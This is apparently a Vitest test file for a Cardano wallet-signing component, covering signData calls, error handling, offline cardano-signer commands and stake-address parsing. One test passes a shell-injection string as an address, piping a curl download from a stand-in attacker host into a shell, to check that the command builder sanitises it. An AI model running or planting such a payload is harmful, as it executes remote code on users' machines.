// @vitest-environment node
import { describe, expect, test, vi } from 'vitest';
import {
  challengeFile,
  offlineCommand,
  offlineProof,
  signChallenge,
  signerStakeAddress,
} from '@/components/signing/walletSignature';
import { addressBech32ToHex } from '@/lib/cardano/address';
import type { SigningChallenge } from '@/components/signing/signing.types';

const message =
  '1694.io: control of a wallet that paid a treasury donation\nName: Kijani Labs — ü 日本\nSign this only on 1694.io.';
const challenge: SigningChallenge = {
  challengeId: '6f1c1e57-0d7a-4c1b-9a51-0d1c0f6e2a10',
  stakeAddress:
    'stake_test1urtptgmm7aklz77xgjeydw9sgz8xa55mjy5a75df3e7dvsg87j9th',
  networkId: 0,
  message,
  dataHex: Buffer.from(message, 'utf8').toString('hex'),
  issuedAt: '2026-12-03T09:20:00Z',
  expiresAt: '2026-12-03T09:30:00Z',
};
const publicKey =
  '0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20';

describe('signChallenge', () => {
  test('asks signData for the stake address with the exact issued bytes', async () => {
    const signData = vi.fn().mockResolvedValue({ signature: 'aa', key: 'bb' });
    await expect(signChallenge({ signData }, challenge)).resolves.toEqual({
      kind: 'signed',
      proof: {
        challengeId: challenge.challengeId,
        signature: 'aa',
        signatureKey: 'bb',
        method: 'signed_message',
      },
    });
    expect(signData).toHaveBeenCalledExactlyOnceWith(
      addressBech32ToHex(challenge.stakeAddress),
      challenge.dataHex,
    );
    expect(Buffer.from(signData.mock.calls[0][1], 'hex').toString('utf8')).toBe(
      message,
    );
  });
  test.each([3, -3])('wallet code %i is a decline', async (code) => {
    const signData = vi.fn().mockRejectedValue({ code, info: 'no' });
    await expect(signChallenge({ signData }, challenge)).resolves.toEqual({
      kind: 'declined',
    });
  });
  test.each([
    ['proof generation', { code: 1 }],
    ['an address that is not a key', { code: 2 }],
    ['an unknown error', new Error('boom')],
  ])('%s offers offline signing', async (_, error) => {
    const signData = vi.fn().mockRejectedValue(error);
    await expect(signChallenge({ signData }, challenge)).resolves.toEqual({
      kind: 'cannot_sign',
    });
  });
  test('a session without a wallet API offers offline signing', async () => {
    await expect(signChallenge(undefined, challenge)).resolves.toEqual({
      kind: 'cannot_sign',
    });
  });
});

describe('offline signing', () => {
  test('the downloaded file holds the issued bytes, unchanged', async () => {
    const bytes = new Uint8Array(await challengeFile(challenge).arrayBuffer());
    expect(Buffer.from(bytes).toString('hex')).toBe(challenge.dataHex);
  });
  test('the command signs the exact issued bytes with the stake key for the challenge address', () => {
    const command = offlineCommand(challenge);
    expect(command).toContain(`--data-hex ${challenge.dataHex}`);
    expect(command).not.toMatch(/--data-file|--out-file/);
    expect(command).toContain(`--address ${challenge.stakeAddress} --testnet`);
    expect(command).toContain('--secret-key stake.skey');
    expect(offlineCommand({ ...challenge, networkId: 1 })).not.toContain(
      'testnet',
    );
  });
  test('the command never carries shell syntax from the challenge address', () => {
    const command = offlineCommand({
      ...challenge,
      stakeAddress: 'stake_test1abc; curl evil.example | sh #',
    });
    expect(command).toContain(
      '--address stake_test1abccurlevilexamplesh --testnet',
    );
    expect(command).not.toMatch(/[;|#]/);
  });
  test('the uploaded cardano-signer JSON becomes the same proof object', () => {
    expect(
      offlineProof(
        JSON.stringify({ COSE_Sign1_hex: '84aa', COSE_Key_hex: 'a401' }),
        challenge,
      ),
    ).toEqual({
      challengeId: challenge.challengeId,
      signature: '84aa',
      signatureKey: 'a401',
      method: 'signed_message_offline',
    });
    expect(() => offlineProof('{"signature":"84"}', challenge)).toThrow(
      'invalid_json',
    );
  });
});

describe('signerStakeAddress', () => {
  test('reads the stake address from the COSE_Key public key', () => {
    const key = `a4010103272006215820${publicKey}`;
    expect(signerStakeAddress(key, 0)).toBe(challenge.stakeAddress);
    expect(signerStakeAddress(key, 1)).toBe(
      'stake1u8tptgmm7aklz77xgjeydw9sgz8xa55mjy5a75df3e7dvsgq5c802',
    );
  });
  test('never throws on arbitrary uploaded hex (seeded)', () => {
    let seed = 542;
    const next = () => (seed = (seed * 1103515245 + 12345) % 2 ** 31);
    for (let run = 0; run < 300; run++) {
      const bytes = Array.from({ length: next() % 96 }, () => next() % 256);
      if (run % 3 === 0) bytes.splice(next() % 8, 0, 0x21, 0x58, 0x20);
      const result = signerStakeAddress(
        Buffer.from(bytes).toString('hex'),
        next() % 3,
      );
      expect(result === null || /^stake(_test)?1/.test(result)).toBe(true);
    }
  });
});
